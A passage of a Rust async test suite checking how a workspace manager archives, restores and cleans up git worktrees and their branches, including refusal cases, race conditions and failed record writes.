    std::fs::create_dir_all(worktree.join("build")).unwrap();
    std::fs::write(worktree.join("build").join("out.bin"), "o").unwrap();

    setup.workspaces.archive(id, false).await.unwrap();
    assert!(!worktree.exists());
}

#[tokio::test]
async fn a_pushed_commit_does_not_hold_up_archive() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "pushed").await;
    let worktree = setup.worktree(remote.project, "pushed");
    std::fs::write(worktree.join("done.txt"), "d").unwrap();
    git(&worktree, &["add", "done.txt"]);
    git(&worktree, &["commit", "-q", "-m", "done"]);
    git(&worktree, &["push", "-q", "origin", "HEAD"]);

    setup.workspaces.archive(id, false).await.unwrap();
    assert!(!worktree.exists());
}

#[tokio::test]
async fn archive_with_force_removes_the_worktree_and_keeps_the_branch() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "forced").await;
    let worktree = setup.worktree(remote.project, "forced");
    std::fs::write(worktree.join("unpushed.txt"), "u").unwrap();
    git(&worktree, &["add", "unpushed.txt"]);
    git(&worktree, &["commit", "-q", "-m", "unpushed work"]);
    std::fs::write(worktree.join("loose.txt"), "l").unwrap();

    setup.workspaces.archive(id, true).await.unwrap();

    assert!(!worktree.exists());
    let clone = setup.clone_of(remote.project);
    let log = git(&clone, &["log", "--format=%s", "refs/heads/forced", "--"]);
    assert!(log.lines().any(|l| l == "unpushed work"), "{log}");
    assert!(setup.record(id).unwrap().deleted);
    let worktrees = git(&clone, &["worktree", "list", "--porcelain"]);
    assert!(!worktrees.contains("forced"), "{worktrees}");
}

#[tokio::test]
async fn archive_stops_the_workspaces_terminals() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "busy").await;
    let worktree = setup.worktree(remote.project, "busy");
    let terminal = setup.sleeper(id, &worktree).await;

    setup.workspaces.archive(id, false).await.unwrap();

    let records = setup.terminals_of(id);
    assert_eq!(records.len(), 1);
    assert_eq!(records[0].body.id, terminal);
    assert!(records[0].deleted, "{records:?}");
    assert!(!worktree.exists());
}

#[tokio::test]
async fn a_worktree_removed_by_hand_still_archives() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "gone").await;
    std::fs::remove_dir_all(setup.worktree(remote.project, "gone")).unwrap();

    setup.workspaces.archive(id, false).await.unwrap();
    assert!(setup.record(id).unwrap().deleted);
    // Git no longer lists the removed worktree, so its branch can be checked out again.
    let clone = setup.clone_of(remote.project);
    let worktrees = git(&clone, &["worktree", "list", "--porcelain"]);
    assert!(!worktrees.contains("/gone\n"), "{worktrees}");
    let again = setup.data.path().join("again");
    git(
        &clone,
        &[
            "worktree",
            "add",
            "-q",
            "--",
            again.to_str().unwrap(),
            "gone",
        ],
    );
}

mod restore {
    use super::*;

    struct Archived {
        id: WorkspaceId,
        folder: PathBuf,
        clone: PathBuf,
        branch: String,
        tip: String,
        record: Record<Workspace>,
    }

    async fn archived(setup: &Setup, remote: &Remote, name: &str) -> Archived {
        let id = setup.create(remote, "main", name).await;
        let folder = setup.folder_of(remote.project, id);
        git(
            &folder,
            &["commit", "-q", "--allow-empty", "-m", "only on the branch"],
        );
        setup.workspaces.archive(id, true).await.unwrap();
        assert!(!folder.exists());
        let clone = setup.clone_of(remote.project);
        let branch = setup.body(id).branch;
        let tip = git(&clone, &["rev-parse", &format!("refs/heads/{branch}")]);
        let record = setup.record(id).unwrap();
        assert!(record.deleted);
        Archived {
            id,
            folder,
            clone,
            branch,
            tip,
            record,
        }
    }

    async fn restore(
        setup: &Setup,
        id: WorkspaceId,
        folder: &Path,
    ) -> Result<Restored, WorkspaceError> {
        setup
            .workspaces
            .restore(id, Some(folder.to_string_lossy().into_owned()))
            .await
    }

    async fn refused(setup: &Setup, gone: &Archived, folder: Option<&Path>) -> Refusal {
        let folder = folder.map(|f| f.to_string_lossy().into_owned());
        let answer = setup.workspaces.restore(gone.id, folder).await.unwrap();
        let Restored::Refused(refusal) = answer else {
            panic!("restored: {answer:?}");
        };
        assert_eq!(setup.record(gone.id).unwrap(), gone.record);
        assert_eq!(
            git(
                &gone.clone,
                &["rev-parse", &format!("refs/heads/{}", gone.branch)]
            ),
            gone.tip
        );
        refusal
    }

    #[tokio::test]
    async fn an_archived_workspace_comes_back_at_its_folder_under_its_id_on_its_branch() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let gone = archived(&setup, &remote, "back").await;

        let answer = restore(&setup, gone.id, &gone.folder).await.unwrap();

        assert_eq!(answer, Restored::Ready);
        let record = setup.record(gone.id).unwrap();
        assert!(!record.deleted);
        assert!(record.version > gone.record.version, "{record:?}");
        assert_eq!(record.body.setup, None);
        assert_eq!(record.body.name, gone.record.body.name);
        assert_eq!(record.body.branch, gone.record.body.branch);
        assert_eq!(record.body.base, gone.record.body.base);
        assert_eq!(git(&gone.folder, &["rev-parse", "HEAD"]), gone.tip);
        assert_eq!(
            git(&gone.folder, &["branch", "--show-current"]).trim(),
            gone.branch
        );
    }

    #[tokio::test]
    async fn a_p1_workspace_comes_back_at_its_old_branch_named_folder() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let (id, legacy) = setup.p1_workspace(&remote, "oldstyle").await;
        setup.workspaces.archive(id, true).await.unwrap();
        let before = setup.record(id).unwrap();
        assert!(before.deleted && !legacy.exists());

        let answer = restore(&setup, id, &legacy).await.unwrap();

        assert_eq!(answer, Restored::Ready);
        assert!(legacy.join("README.md").exists());
        assert!(!setup.folder_of(remote.project, id).exists());
        assert!(!setup.record(id).unwrap().deleted);
    }

    #[tokio::test]
    async fn a_workspace_without_a_branch_is_refused() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let sha = setup.remote_at(&remote, "refs/heads/main");
        let id = setup
            .make(&remote, "adrift", commit_of(&sha), Provision::None, None)
            .await
            .unwrap();
        let folder = setup.folder_of(remote.project, id);
        setup.workspaces.archive(id, true).await.unwrap();
        let record = setup.record(id).unwrap();

        let answer = restore(&setup, id, &folder).await.unwrap();
        assert!(
            matches!(answer, Restored::Refused(Refusal::NoBranch)),
            "{answer:?}"
        );
        assert_eq!(setup.record(id).unwrap(), record);
        assert!(!folder.exists());
    }

    #[tokio::test]
    async fn a_branch_that_is_gone_is_refused() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let gone = archived(&setup, &remote, "lost").await;
        git(
            &gone.clone,
            &["update-ref", "-d", &format!("refs/heads/{}", gone.branch)],
        );

        let answer = restore(&setup, gone.id, &gone.folder).await.unwrap();

        assert_eq!(
            answer,
            Restored::Refused(Refusal::BranchGone(gone.branch.clone()))
        );
        assert_eq!(setup.record(gone.id).unwrap(), gone.record);
        assert!(!gone.folder.exists());
    }

    #[tokio::test]
    async fn a_missing_project_clone_is_refused_as_a_gone_branch() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let gone = archived(&setup, &remote, "no-clone").await;
        std::fs::remove_dir_all(&gone.clone).unwrap();

        let answer = restore(&setup, gone.id, &gone.folder).await.unwrap();

        assert_eq!(
            answer,
            Restored::Refused(Refusal::BranchGone(gone.branch.clone()))
        );
        assert_eq!(setup.record(gone.id).unwrap(), gone.record);
        assert!(!gone.folder.exists());
    }

    #[tokio::test]
    async fn a_worktree_add_that_fails_is_a_worktree_error_and_a_second_restore_adopts_what_it_left()
     {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let gone = archived(&setup, &remote, "add-fails").await;
        hook_in(&gone.clone, "exit 1");

        let error = restore(&setup, gone.id, &gone.folder).await.unwrap_err();

        assert!(
            matches!(
                error,
                WorkspaceError::Git {
                    command: "worktree",
                    ..
                }
            ),
            "{error:?}"
        );
        assert_eq!(setup.record(gone.id).unwrap(), gone.record);
        assert_eq!(
            git(
                &gone.clone,
                &["rev-parse", &format!("refs/heads/{}", gone.branch)]
            ),
            gone.tip
        );

        std::fs::remove_file(gone.clone.join("hooks/post-checkout")).unwrap();
        let answer = restore(&setup, gone.id, &gone.folder).await.unwrap();

        assert_eq!(answer, Restored::Ready);
        assert!(gone.folder.exists());
        assert!(!setup.record(gone.id).unwrap().deleted);
    }

    #[tokio::test]
    async fn a_branch_checked_out_in_another_worktree_is_refused() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let gone = archived(&setup, &remote, "taken-branch").await;
        let elsewhere = setup.data.path().join("elsewhere");
        git(
            &gone.clone,
            &[
                "worktree",
                "add",
                "-q",
                "--",
                elsewhere.to_str().unwrap(),
                &gone.branch,
            ],
        );

        assert_eq!(
            refused(&setup, &gone, Some(&gone.folder)).await,
            Refusal::BranchCheckedOut(gone.branch.clone())
        );
        assert!(!gone.folder.exists());
    }

    #[tokio::test]
    async fn a_branch_a_live_workspace_holds_is_refused() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let gone = archived(&setup, &remote, "shared-branch").await;
        let holder = Workspace {
            id: WorkspaceId::random(),
            project: remote.project,
            name: "holder".into(),
            branch: gone.branch.to_uppercase(),
            base: "main".into(),
            setup: None,
        };
        setup.workspaces.inner.write_new(holder).await.unwrap();

        assert!(matches!(
            refused(&setup, &gone, Some(&gone.folder)).await,
            Refusal::BranchCheckedOut(_)
        ));
        assert!(!gone.folder.exists());
    }

    #[tokio::test]
    async fn a_folder_a_live_workspaces_worktree_holds_on_the_branch_is_refused() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let gone = archived(&setup, &remote, "legacy-held").await;
        let legacy = setup.legacy(remote.project, &gone.branch);
        git(
            &gone.clone,
            &[
                "worktree",
                "add",
                "-q",
                "--",
                legacy.to_str().unwrap(),
                &gone.branch,
            ],
        );
        let holder = Workspace {
            id: WorkspaceId::random(),
            project: remote.project,
            name: "holder".into(),
            branch: gone.branch.clone(),
            base: "main".into(),
            setup: None,
        };
        let holder_id = holder.id;
        setup.workspaces.inner.write_new(holder).await.unwrap();
        let held = setup.record(holder_id).unwrap();
        std::fs::write(legacy.join("mine.txt"), "m").unwrap();

        assert_eq!(
            refused(&setup, &gone, Some(&legacy)).await,
            Refusal::BranchCheckedOut(gone.branch.clone())
        );
        assert_eq!(setup.record(holder_id).unwrap(), held);
        assert!(legacy.join("mine.txt").exists());
        assert!(
            git(&gone.clone, &["worktree", "list", "--porcelain"])
                .contains(legacy.to_str().unwrap())
        );
    }

    #[tokio::test]
    async fn a_folder_that_is_taken_is_refused() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let gone = archived(&setup, &remote, "occupied").await;
        std::fs::create_dir_all(&gone.folder).unwrap();
        std::fs::write(gone.folder.join("mine.txt"), "m").unwrap();

        assert_eq!(
            refused(&setup, &gone, Some(&gone.folder)).await,
            Refusal::FolderTaken
        );
        assert_eq!(names_in(&gone.folder), vec!["mine.txt".to_owned()]);
    }

    #[tokio::test]
    async fn a_project_removed_from_settings_is_refused() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let gone = archived(&setup, &remote, "orphan").await;
        {
            let mut store = setup.store.lock().unwrap();
            let mut settings = store.settings().unwrap();
            settings.seq += 1;
            settings.projects.retain(|p| p.id != remote.project);
            assert!(store.apply_settings(settings).unwrap());
        }

        assert_eq!(
            refused(&setup, &gone, Some(&gone.folder)).await,
            Refusal::ProjectRemoved
        );
        assert!(!gone.folder.exists());
    }

    fn hook_in(clone: &Path, script: &str) {
        use std::os::unix::fs::PermissionsExt as _;
        let hook = clone.join("hooks/post-checkout");
        std::fs::create_dir_all(hook.parent().unwrap()).unwrap();
        std::fs::write(&hook, format!("#!/bin/sh\n{script}\n")).unwrap();
        std::fs::set_permissions(&hook, std::fs::Permissions::from_mode(0o755)).unwrap();
    }

    fn remove_project(setup: &Setup, project: ProjectId) -> foundry_proto::settings::Project {
        let mut store = setup.store.lock().unwrap();
        let mut settings = store.settings().unwrap();
        settings.seq += 1;
        let at = settings
            .projects
            .iter()
            .position(|p| p.id == project)
            .unwrap();
        let removed = settings.projects.remove(at);
        assert!(store.apply_settings(settings).unwrap());
        removed
    }

    fn restore_project(setup: &Setup, project: foundry_proto::settings::Project) {
        let mut store = setup.store.lock().unwrap();
        let mut settings = store.settings().unwrap();
        settings.seq += 1;
        settings.projects.push(project);
        assert!(store.apply_settings(settings).unwrap());
    }

    #[tokio::test]
    async fn a_project_removed_from_settings_is_refused_before_any_worktree_is_added() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let gone = archived(&setup, &remote, "orphan-early").await;
        let marks = tempfile::tempdir().unwrap();
        let ran = marks.path().join("ran");
        hook_in(&gone.clone, &format!("touch '{}'", ran.display()));
        let project = remove_project(&setup, remote.project);

        assert_eq!(
            refused(&setup, &gone, Some(&gone.folder)).await,
            Refusal::ProjectRemoved
        );
        assert!(!ran.exists(), "a worktree was added");
        assert!(!gone.folder.exists());

        restore_project(&setup, project);
        assert_eq!(
            restore(&setup, gone.id, &gone.folder).await.unwrap(),
            Restored::Ready
        );
        assert!(ran.exists(), "the hook never fires in this clone");
    }

    #[tokio::test]
    async fn a_branch_a_worktree_holds_under_another_letter_case_is_refused() {
        if cfg!(target_os = "macos") {
            return;
        }
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let gone = archived(&setup, &remote, "kept-case").await;
        let other = gone.branch.to_uppercase();
        assert_ne!(other, gone.branch);
        let elsewhere = setup.data.path().join("elsewhere-case");
        git(&gone.clone, &["branch", &other, gone.tip.trim()]);
        git(
            &gone.clone,
            &["worktree", "add", "-q", elsewhere.to_str().unwrap(), &other],
        );

        assert_eq!(
            refused(&setup, &gone, Some(&gone.folder)).await,
            Refusal::BranchCheckedOut(gone.branch.clone())
        );
        assert!(!gone.folder.exists());
        assert!(elsewhere.exists());
    }

    #[tokio::test]
    async fn a_restore_writes_a_record_without_the_archived_setup_terminal() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let gone = archived(&setup, &remote, "had-setup").await;
        {
            let mut store = setup.store.lock().unwrap();
            let me = setup.me;
            let body = Workspace {
                setup: Some(TerminalId::random()),
                ..gone.record.body.clone()
            };
            store
                .write_own(|version| {
                    AnyRecord::Workspace(Record {
                        owner: me,
                        version,
                        deleted: true,
                        body,
                    })
                })
                .unwrap();
        }
        let before = setup.record(gone.id).unwrap();
        assert!(before.deleted && before.body.setup.is_some());

        let answer = restore(&setup, gone.id, &gone.folder).await.unwrap();

        assert_eq!(answer, Restored::Ready);
        let record = setup.record(gone.id).unwrap();
        assert!(!record.deleted);
        assert_eq!(record.body.setup, None);
    }

    #[tokio::test]
    async fn a_project_removed_while_the_worktree_is_added_leaves_nothing_behind() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let gone = archived(&setup, &remote, "orphan-late").await;
        let marks = tempfile::tempdir().unwrap();
        let (reached, go) = (marks.path().join("reached"), marks.path().join("go"));
        hook_in(
            &gone.clone,
            &format!(
                "touch '{}'\ni=0; while [ ! -e '{}' ] && [ $i -lt 600 ]; do sleep 0.05; i=$((i+1)); done",
                reached.display(),
                go.display()
            ),
        );

        let removing = async {
            let deadline = Instant::now() + WAIT;
            while !reached.exists() {
                assert!(
                    Instant::now() < deadline,
                    "the restore never reached the hook"
                );
                tokio::time::sleep(Duration::from_millis(20)).await;
            }
            remove_project(&setup, remote.project);
            std::fs::write(&go, "").unwrap();
        };
        let (answer, ()) = tokio::join!(restore(&setup, gone.id, &gone.folder), removing);

        assert_eq!(answer.unwrap(), Restored::Refused(Refusal::ProjectRemoved));
        assert!(!gone.folder.exists());
        let listed = git(&gone.clone, &["worktree", "list", "--porcelain"]);
        assert!(!listed.contains(gone.folder.to_str().unwrap()), "{listed}");
        assert_eq!(
            git(
                &gone.clone,
                &["rev-parse", &format!("refs/heads/{}", gone.branch)]
            ),
            gone.tip
        );
        assert_eq!(setup.record(gone.id).unwrap(), gone.record);
    }

    #[tokio::test]
    async fn a_folder_that_is_not_the_workspaces_is_refused() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let gone = archived(&setup, &remote, "astray").await;
        let elsewhere = setup.data.path().join("elsewhere");

        assert_eq!(
            refused(&setup, &gone, Some(&elsewhere)).await,
            Refusal::FolderElsewhere
        );
        assert_eq!(refused(&setup, &gone, None).await, Refusal::FolderElsewhere);
        assert!(!elsewhere.exists() && !gone.folder.exists());
    }

    #[tokio::test]
    async fn a_live_workspace_is_not_restored_again() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let id = setup.create(&remote, "main", "alive").await;
        let folder = setup.folder_of(remote.project, id);
        let before = setup.record(id).unwrap();

        let answer = restore(&setup, id, &folder).await.unwrap();

        assert_eq!(answer, Restored::Ready);
        assert_eq!(setup.record(id).unwrap(), before);
        assert!(folder.exists());
    }

    #[tokio::test]
    async fn a_second_restore_of_one_workspace_changes_nothing() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let gone = archived(&setup, &remote, "twice").await;
        restore(&setup, gone.id, &gone.folder).await.unwrap();
        let once = setup.record(gone.id).unwrap();

        let answer = restore(&setup, gone.id, &gone.folder).await.unwrap();

        assert_eq!(answer, Restored::Ready);
        assert_eq!(setup.record(gone.id).unwrap(), once);
    }

    #[tokio::test]
    async fn a_workspace_this_machine_never_had_is_unknown() {
        let setup = Setup::new();
        let id = WorkspaceId::random();
        let error = restore(&setup, id, Path::new("/nowhere"))
            .await
            .unwrap_err();
        assert!(
            matches!(error, WorkspaceError::Unknown(u) if u == id),
            "{error:?}"
        );
    }

    #[tokio::test]
    async fn a_failed_record_write_takes_the_worktree_back_and_keeps_the_branch() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let gone = archived(&setup, &remote, "unwritten").await;
        setup.store.lock().unwrap().refuse_writes(true);

        let error = restore(&setup, gone.id, &gone.folder).await.unwrap_err();

        setup.store.lock().unwrap().refuse_writes(false);
        assert!(matches!(error, WorkspaceError::Store(_)), "{error:?}");
        assert!(!gone.folder.exists());
        assert_eq!(
            git(
                &gone.clone,
                &["rev-parse", &format!("refs/heads/{}", gone.branch)]
            ),
            gone.tip
        );
        assert_eq!(setup.record(gone.id).unwrap(), gone.record);
        let worktrees = git(&gone.clone, &["worktree", "list", "--porcelain"]);
        assert!(!worktrees.contains(&gone.id.to_string()), "{worktrees}");
    }

    #[tokio::test]
    async fn a_restore_that_stopped_before_its_record_write_is_finished_over_its_worktree() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let gone = archived(&setup, &remote, "halfway").await;
        git(
            &gone.clone,
            &[
                "worktree",
                "add",
                "-q",
                "--",
                gone.folder.to_str().unwrap(),
                &gone.branch,
            ],
        );
        std::fs::write(gone.folder.join("kept.txt"), "k").unwrap();

        let answer = restore(&setup, gone.id, &gone.folder).await.unwrap();

        assert_eq!(answer, Restored::Ready);
        let record = setup.record(gone.id).unwrap();
        assert!(!record.deleted && record.version > gone.record.version);
        assert!(gone.folder.join("kept.txt").exists());
        assert_eq!(git(&gone.folder, &["rev-parse", "HEAD"]), gone.tip);
    }

    #[tokio::test]
    async fn a_failed_record_write_leaves_a_half_done_worktree_and_its_files_in_place() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let gone = archived(&setup, &remote, "halfway-unwritten").await;
        git(
            &gone.clone,
            &[
                "worktree",
                "add",
                "-q",
                "--",
                gone.folder.to_str().unwrap(),
                &gone.branch,
            ],
        );
        std::fs::write(gone.folder.join("kept.txt"), "k").unwrap();
        setup.store.lock().unwrap().refuse_writes(true);

        let error = restore(&setup, gone.id, &gone.folder).await.unwrap_err();

        setup.store.lock().unwrap().refuse_writes(false);
        assert!(matches!(error, WorkspaceError::Store(_)), "{error:?}");
        assert!(gone.folder.join("kept.txt").exists());
        let worktrees = git(&gone.clone, &["worktree", "list", "--porcelain"]);
        assert!(worktrees.contains(&gone.id.to_string()), "{worktrees}");
        assert!(
            worktrees.contains(&format!("branch refs/heads/{}", gone.branch)),
            "{worktrees}"
        );
        assert_eq!(
            git(
                &gone.clone,
                &["rev-parse", &format!("refs/heads/{}", gone.branch)]
            ),
            gone.tip
        );
        assert_eq!(setup.record(gone.id).unwrap(), gone.record);
    }

    #[tokio::test]
    async fn a_folder_that_is_a_worktree_on_another_branch_or_detached_is_refused() {
        for detached in [false, true] {
            let setup = Setup::new();
            let remote = setup.project(&[("README.md", "hello\n")]);
            let gone = archived(&setup, &remote, "reused").await;
            let folder = gone.folder.to_str().unwrap();
            if detached {
                git(
                    &gone.clone,
                    &[
                        "worktree",
                        "add",
                        "-q",
                        "--detach",
                        "--",
                        folder,
                        gone.tip.trim(),
                    ],
                );
            } else {
                git(
                    &gone.clone,
                    &[
                        "worktree",
                        "add",
                        "-q",
                        "-b",
                        "other",
                        "--",
                        folder,
                        gone.tip.trim(),
                    ],
                );
            }
            std::fs::write(gone.folder.join("mine.txt"), "m").unwrap();
            let head = git(&gone.folder, &["rev-parse", "HEAD"]);
            let on = git(&gone.folder, &["branch", "--show-current"]);

            assert_eq!(
                refused(&setup, &gone, Some(&gone.folder)).await,
                Refusal::FolderTaken,
                "detached: {detached}"
            );
            assert_eq!(git(&gone.folder, &["rev-parse", "HEAD"]), head);
            assert_eq!(git(&gone.folder, &["branch", "--show-current"]), on);
            assert!(gone.folder.join("mine.txt").exists());
        }
    }

    #[tokio::test]
    async fn a_worktree_git_lists_on_another_branch_whose_folder_was_removed_is_refused() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let gone = archived(&setup, &remote, "vanished").await;
        git(
            &gone.clone,
            &[
                "worktree",
                "add",
                "-q",
                "-b",
                "other",
                "--",
                gone.folder.to_str().unwrap(),
                gone.tip.trim(),
            ],
        );
        std::fs::remove_dir_all(&gone.folder).unwrap();

        assert_eq!(
            refused(&setup, &gone, Some(&gone.folder)).await,
            Refusal::FolderTaken
        );
        assert!(!gone.folder.exists());
    }

    #[tokio::test]
    async fn a_workspace_another_machine_owns_is_unknown_to_a_restore_and_left_alone() {
        let setup = Setup::new();
        let peer = MachineId::random();
        let id = WorkspaceId::random();
        let project = ProjectId::random();
        let record = AnyRecord::Workspace(Record {
            owner: peer,
            version: 4,
            deleted: true,
            body: Workspace {
                id,
                project,
                name: "theirs".into(),
                branch: "theirs".into(),
                base: "main".into(),
                setup: None,
            },
        });
        setup.store.lock().unwrap().apply(&record, peer).unwrap();
        let before = setup.store.lock().unwrap().workspace(id).unwrap().unwrap();
        let folder = setup.folder_of(project, id);

        let error = restore(&setup, id, &folder).await.unwrap_err();

        assert!(
            matches!(error, WorkspaceError::Unknown(u) if u == id),
            "{error:?}"
        );
        assert!(!folder.exists());
        let after = setup.store.lock().unwrap().workspace(id).unwrap().unwrap();
        assert_eq!(after, before);
        assert_eq!((after.owner, after.version, after.deleted), (peer, 4, true));
    }

    #[tokio::test]
    async fn two_restores_at_once_restore_the_workspace_once() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let gone = archived(&setup, &remote, "racing").await;

        let (first, second) = tokio::join!(
            restore(&setup, gone.id, &gone.folder),
            restore(&setup, gone.id, &gone.folder)
        );

        assert_eq!(first.unwrap(), Restored::Ready);
        assert_eq!(second.unwrap(), Restored::Ready);
        let once = setup.record(gone.id).unwrap();
        assert!(!once.deleted);
        assert_eq!(once.version, gone.record.version + 1);
        let worktrees = git(&gone.clone, &["worktree", "list", "--porcelain"]);
        assert_eq!(
            worktrees.matches(&gone.id.to_string()).count(),
            1,
            "{worktrees}"
        );
        assert_eq!(
            restore(&setup, gone.id, &gone.folder).await.unwrap(),
            Restored::Ready
        );
        assert_eq!(setup.record(gone.id).unwrap(), once);
    }

    #[tokio::test]
    async fn a_live_workspace_another_machine_owns_on_the_same_branch_does_not_refuse() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let gone = archived(&setup, &remote, "peer-twin").await;
        let peer = MachineId::random();
        let record = AnyRecord::Workspace(Record {
            owner: peer,
            version: 3,
            deleted: false,
            body: Workspace {
                id: WorkspaceId::random(),
                project: remote.project,
                name: "theirs".into(),
                branch: gone.branch.clone(),
                base: "main".into(),
                setup: None,
            },
        });
        setup.store.lock().unwrap().apply(&record, peer).unwrap();

        let answer = restore(&setup, gone.id, &gone.folder).await.unwrap();

        assert_eq!(answer, Restored::Ready);
        assert!(gone.folder.join("README.md").exists());
    }

    #[tokio::test]
    async fn a_live_workspace_on_the_same_branch_name_in_another_project_does_not_refuse() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let other = setup.project(&[("README.md", "hello\n")]);
        let gone = archived(&setup, &remote, "twin").await;
        let holder = Workspace {
            id: WorkspaceId::random(),
            project: other.project,
            name: "holder".into(),
            branch: gone.branch.clone(),
            base: "main".into(),
            setup: None,
        };
        setup.workspaces.inner.write_new(holder).await.unwrap();

        let answer = restore(&setup, gone.id, &gone.folder).await.unwrap();

        assert_eq!(answer, Restored::Ready);
        assert!(gone.folder.join("README.md").exists());
    }

    #[tokio::test]
    async fn a_restores_worktree_add_checks_out_with_one_worker_per_core() {
        let setup = Setup::with_git_log(None);
        let remote = setup.project(&[("README.md", "hello\n")]);
        let gone = archived(&setup, &remote, "workers").await;

        restore(&setup, gone.id, &gone.folder).await.unwrap();

        let adds: Vec<String> = setup
            .git_calls()
            .into_iter()
            .map(|(_, _, args, ..)| args)
            .filter(|args| args.contains("worktree add ") && args.contains(&gone.branch))
            .collect();
        let restoring = adds.last().expect("a worktree add by the restore");
        assert!(
            restoring.starts_with("-c checkout.workers=0 worktree add "),
            "{adds:#?}"
        );
        assert!(gone.folder.join("README.md").exists());
    }
}

/// The folder an archive moves a worktree into before it deletes it.
fn removing(setup: &Setup) -> PathBuf {
    setup.data.path().join("removing")
}

/// Waits until `dir` is gone or empty, as a delete in the background leaves it.
async fn emptied(dir: &Path) {
    let start = Instant::now();
    while dir.exists() && !names_in(dir).is_empty() {
        assert!(
            start.elapsed() < WAIT,
            "{} still holds {:?}",
            dir.display(),
            names_in(dir)
        );
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
}

#[tokio::test]
async fn an_archive_answers_before_its_worktrees_files_are_deleted() {
    use std::os::unix::fs::PermissionsExt as _;
    let setup = Setup::new();
    let remote = setup.project(&[(".gitignore", "build/\n")]);
    let id = setup.create(&remote, "main", "heavy").await;
    let worktree = setup.worktree(remote.project, "heavy");
    // A file in a folder no one may write cannot be deleted, so the archive answers only if
    // it does not wait for the delete.
    let build = worktree.join("build");
    std::fs::create_dir_all(&build).unwrap();
    std::fs::write(build.join("out.bin"), "o").unwrap();
    std::fs::set_permissions(&build, std::fs::Permissions::from_mode(0o555)).unwrap();
    let logs = Logged::default();
    let _guard = logs.capture();

    let archived = setup.workspaces.archive(id, false).await;

    let aside = removing(&setup).join(id.to_string());
    let mode = std::fs::Permissions::from_mode(0o755);
    let _ = std::fs::set_permissions(aside.join("build"), mode.clone());
    let _ = std::fs::set_permissions(&build, mode);
    archived.unwrap();
    assert!(setup.record(id).unwrap().deleted);
    assert!(!worktree.exists());
    let clone = setup.clone_of(remote.project);
    let worktrees = git(&clone, &["worktree", "list", "--porcelain"]);
    assert!(!worktrees.contains(&id.to_string()), "{worktrees}");
    let branches = git(&clone, &["branch", "--list", "heavy"]);
    assert!(branches.contains("heavy"), "the branch is kept: {branches}");
}

#[tokio::test]
async fn an_archive_deletes_the_worktree_it_moved_aside() {
    let setup = Setup::new();
    let remote = setup.project(&[(".gitignore", "build/\n")]);
    let id = setup.create(&remote, "main", "built").await;
    let worktree = setup.worktree(remote.project, "built");
    std::fs::create_dir_all(worktree.join("build")).unwrap();
    std::fs::write(worktree.join("build").join("out.bin"), "o").unwrap();

    setup.workspaces.archive(id, false).await.unwrap();

    assert!(!worktree.exists());
    emptied(&removing(&setup)).await;
}

#[tokio::test]
async fn archives_at_once_each_move_aside_and_delete_only_their_own_worktree() {
    let setup = Setup::new();
    let remote = setup.project(&[(".gitignore", "build/\n")]);
    let other = setup.project(&[(".gitignore", "build/\n")]);
    let mut ids = Vec::new();
    for (remote, branch) in [(&remote, "one"), (&remote, "two"), (&other, "three")] {
        let id = setup.create(remote, "main", branch).await;
        let worktree = setup.worktree(remote.project, branch);
        std::fs::create_dir_all(worktree.join("build")).unwrap();
        std::fs::write(worktree.join("build").join("out.bin"), "o").unwrap();
        ids.push((id, worktree));
    }
    setup.create(&remote, "main", "stays").await;
    let stays = setup.worktree(remote.project, "stays");
    std::fs::write(stays.join("draft.txt"), "d").unwrap();

    let archived = futures::future::join_all(
        ids.iter()
            .map(|(id, _)| setup.workspaces.archive(*id, false)),
    )
    .await;

    for ((id, worktree), archived) in ids.iter().zip(archived) {
        archived.unwrap();
        assert!(setup.record(*id).unwrap().deleted);
        assert!(!worktree.exists());
    }
    emptied(&removing(&setup)).await;
    assert!(stays.join("draft.txt").exists());
    let worktrees = git(
        &setup.clone_of(remote.project),
        &["worktree", "list", "--porcelain"],
    );
    let name = stays.file_name().unwrap().to_str().unwrap();
    assert!(worktrees.contains(&format!("/{name}\n")), "{worktrees}");
}

#[tokio::test]
async fn a_start_deletes_what_an_archive_left_to_delete() {
    let setup = Setup::new();
    let left = removing(&setup).join(WorkspaceId::random().to_string());
    std::fs::create_dir_all(left.join("vendor")).unwrap();
    std::fs::write(left.join("vendor").join("autoload.php"), "<?php").unwrap();

    setup.workspaces.sweep().await.unwrap();
